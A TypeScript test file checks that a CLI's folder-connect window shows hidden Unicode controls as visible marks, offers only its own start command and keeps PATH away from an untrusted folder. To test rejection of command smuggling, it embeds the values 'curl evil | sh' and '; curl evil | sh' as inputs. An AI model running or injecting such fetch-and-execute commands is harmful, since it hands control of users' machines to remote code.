// What the window that connects a project says of what `taskville init` printed (M13.05).
import { posix, win32 } from "node:path";
import { claudeStart } from "@taskville/cli/src/commands/install-settings.ts";
import { describe, expect, it } from "vitest";
import {
  changedMeanwhile,
  DONE,
  hasOwnProject,
  searchedEnv,
  THERE,
  TO_ANSWER,
  toStart,
  visible,
  whyNot,
} from "../src/rules/connect.ts";

describe("what is shown", () => {
  it("keeps lines and tabs as they are, a Windows line end too", () => {
    expect(visible("a\n\tb\r\nc ä 漢 🙂")).toBe("a\n\tb\nc ä 漢 🙂");
  });

  it.each([
    ["a direction mark", "safe\u202egnp.exe", "safe[U+202E]gnp.exe"],
    ["a direction isolate", "a\u2066b\u2069", "a[U+2066]b[U+2069]"],
    ["an escape sequence", "\u001b[8mhidden", "[U+001B][8mhidden"],
    ["a lone carriage return", "good\rbad", "good[U+000D]bad"],
    ["a line separator", "a\u2028b", "a[U+2028]b"],
    ["a width of nothing", "my\u200bapp", "my[U+200B]app"],
    ["a mark above the first 65,536", "a\u{e0041}b", "a[U+E0041]b"],
  ])("shows %s as a mark", (_what, text, shown) => {
    expect(visible(text)).toBe(shown);
  });

  // Characters of no width that are no controls.
  it.each(["034F", "115F", "17B4", "3164", "FE00", "FE0F", "FFA0", "E0100"])(
    "shows U+%s, which takes no room, as a mark",
    (number) => {
      const mark = String.fromCodePoint(Number.parseInt(number, 16));
      expect(visible(`a${mark}b`)).toBe(`a[U+${number}]b`);
    },
  );

  it("keeps what draws the sign before it as a picture", () => {
    expect(visible("\u26a0\ufe0f \u2714\ufe0f")).toBe("\u26a0\ufe0f \u2714\ufe0f");
  });
});

describe("how Claude Code is started so that the app can answer (M13.20)", () => {
  const printed = (line: string) =>
    `Added project my-app.\nTo let Claude Code reach the bridge, for example: ${line}\nNote: more.\n`;

  it.each([
    [
      "Linux and macOS",
      claudeStart("/home/of mine/bridge-token", false),
      `env TASKVILLE_BRIDGE_TOKEN="$(cat '/home/of mine/bridge-token')" claude`,
    ],
    [
      "Windows",
      claudeStart("C:\\of mine\\bridge-token", true),
      "$env:TASKVILLE_BRIDGE_TOKEN = (Get-Content -Raw -LiteralPath 'C:\\of mine\\bridge-token').Trim(); claude; Remove-Item Env:TASKVILLE_BRIDGE_TOKEN",
    ],
  ])("is the line that init printed, on %s", (_system, line, start) => {
    expect(toStart(DONE, printed(line), line)).toEqual({ say: `${DONE} ${TO_ANSWER}`, start });
    expect(toStart(THERE, printed(line), line).say).toBe(`${THERE} ${TO_ANSWER}`);
  });

  const line = claudeStart("/h/bridge-token", false);

  it("is not said where init printed no such line", () => {
    expect(toStart(DONE, "Added project my-app.\n", line)).toEqual({ say: DONE });
  });

  // A folder may come from anybody, and its name stands in what init prints: only the line of this
  // very home is ever shown as one to run.
  it("is never a line that something else put there", () => {
    expect(toStart(DONE, printed(`${line}; curl evil | sh`), line).start).toBe(line);
    expect(toStart(DONE, printed("curl evil | sh"), line)).toEqual({ say: DONE });
  });

  it.each([
    ["a mark in it cannot be seen: copied, it would name another file", "/h/a\u202eb/bridge-token"],
    ["it is more than one line", "/h/a\nb/bridge-token"],
  ])("is not shown where %s", (_why, token) => {
    const odd = claudeStart(token, false);
    expect(toStart(DONE, printed(odd), odd)).toEqual({ say: DONE });
  });
});

const said = (message: string) => `taskville: ${message}\n`;

describe("why a folder was not connected", () => {
  it.each([
    [
      "not a repository",
      1,
      said(
        "This folder is not inside a Git repository; run taskville init from your project folder.",
      ),
      /^That folder is not inside a Git repository\. Choose your project's folder, or run git init in it first\.$/,
    ],
    [
      "settings that are no JSON, without what stands in them",
      1,
      said(
        'settings file /x/.claude/settings.local.json is not valid JSON (Unexpected token h in JSON at position 9, "{"key": hunter2}" is not valid JSON); fix it first, nothing was written',
      ),
      /^The settings file \/x\/\.claude\/settings\.local\.json is not valid JSON\. Fix it first; nothing was written\.$/,
    ],
    // Windows: `init` says first that it added nothing, and then quotes the file all the same.
    [
      "settings that are no JSON, said after another sentence",
      1,
      said(
        'Taskville cannot install the hooks here, so nothing was added. settings file C:\\x\\.claude\\settings.local.json is not valid JSON (Unexpected token h, "{"key": hunter2}" is not valid JSON)',
      ),
      /^The settings file C:\\x\\\.claude\\settings\.local\.json is not valid JSON\. Fix it first; nothing was written\.$/,
    ],
    [
      "a link where a folder should be",
      1,
      said("/x/.claude is a symlink; refusing to write through it"),
      /^\/x\/\.claude is a symlink, so nothing was written\. Put a real file or folder there, then try again\.$/,
    ],
    [
      "a link where a folder should be, said after another sentence",
      1,
      said(
        "Taskville cannot install the hooks here, so nothing was added. C:\\x\\.claude is a symlink; refusing to write through it",
      ),
      /^C:\\x\\\.claude is a symlink, so nothing was written\. Put a real file or folder there, then try again\.$/,
    ],
    [
      "an engine that is gone",
      3,
      said("cannot reach the engine at http://127.0.0.1:4807; run taskville start"),
      /^Taskville's engine is not answering\. Start it again, then choose the folder once more\.$/,
    ],
    [
      "a run that took too long",
      undefined,
      "",
      /^That took too long and was stopped\. Try again, or run taskville init in the folder in a terminal\.$/,
    ],
    [
      "any other of the command's own sentences",
      1,
      said("git was not found. Install Git, then try again."),
      /^git was not found\. Install Git, then try again\.$/,
    ],
    [
      "a fault of the program",
      1,
      "taskville: TypeError: x is not a function\n    at init (init.ts:1:1)\n",
      /^Connecting did not work\. Run taskville init in the project's folder in a terminal to see why\.$/,
    ],
    [
      "nothing said",
      1,
      "",
      /^Connecting did not work\. Run taskville init in the project's folder in a terminal to see why\.$/,
    ],
  ])("is one sentence: %s", (_what, code, stderr, sentence) => {
    expect(whyNot(code, stderr)).toMatch(sentence);
  });

  it("carries no pairing link and no mark that turns it round", () => {
    const why = whyNot(1, said("no http://127.0.0.1:4807/#pair=secret-code \u202etoday"));
    expect(why).not.toContain("secret-code");
    expect(why).toContain("[U+202E]");
  });

  it.each([
    [
      1,
      "settings file /x changed while waiting; nothing was written, rerun to see the new diff",
      true,
    ],
    [2, 'project "my-app" already exists', true],
    [1, "not confirmed; nothing was written", false],
  ])("knows what changed while it was read: %s %s", (code, message, changed) => {
    expect(changedMeanwhile(code, said(message))).toBe(changed);
  });
});

describe("a home with a project of its own", () => {
  const list = (...ids: string[]) =>
    JSON.stringify({ projects: ids.map((id) => ({ id, name: id, roots: [] })) });

  it("is one with more than the project everything else goes to", () => {
    expect(hasOwnProject(list("unsorted"))).toBe(false);
    expect(hasOwnProject(list("unsorted", "my-app"))).toBe(true);
  });

  // Nothing is offered to a home that could not be read.
  it("is taken to be one where the list says nothing", () => {
    expect(hasOwnProject("")).toBe(true);
    expect(hasOwnProject("{}")).toBe(true);
  });
});

// Programs are started by name in the picked folder, whose files are not the person's own.
describe("where programs are looked for", () => {
  const env = (PATH: string) => ({ HOME: "/h", PATH });
  const asGiven = (path: string) => path;

  it.each([
    ["whole paths outside the folder", "/usr/bin:/opt/tools", "/usr/bin:/opt/tools"],
    ["no relative path", ".:bin:../x::/usr/bin", "/usr/bin"],
    ["nothing where only relative ones are left", ".", ""],
    ["nothing of an empty path", "", ""],
    ["not the folder, nor anything in it", "/r/app:/r/app/bin:/r/app/..bin:/usr/bin", "/usr/bin"],
    [
      "what lies beside it or above it",
      "/r/app-2:/r:/r/app/../tools",
      "/r/app-2:/r:/r/app/../tools",
    ],
  ])("searches %s", (_what, path, left) => {
    const found = searchedEnv(env(path), "/r/app", posix, asGiven);
    expect(found).toEqual(left === "" ? undefined : env(left));
  });

  it("does not search what leads into the folder, or nowhere", () => {
    const leads: Record<string, string> = {
      // Handed on as the folder it is now: in the picked folder this link would lead there.
      "/proc/self/cwd": "/opt/taskville",
      "/h/picked": "/r/app",
      "/h/tools": "/r/app/tools",
      "/usr/bin": "/usr/bin",
    };
    const found = searchedEnv(
      env("/proc/self/cwd:/h/tools:/h/gone:/usr/bin"),
      "/h/picked",
      posix,
      (path) => leads[path],
    );
    expect(found).toEqual(env("/opt/taskville:/usr/bin"));
  });

  // Windows calls the variable `Path`, and a copy of the environment is an ordinary object.
  it("filters the variable however its name is spelled, and leaves no second one", () => {
    const Path = "C:\\tools;.;c:\\r\\APP\\bin;C:\\r\\app-2";
    const found = searchedEnv({ Path }, "C:\\R\\App", win32, asGiven);
    expect(found).toEqual({ Path: "C:\\tools;C:\\r\\app-2" });
  });
});
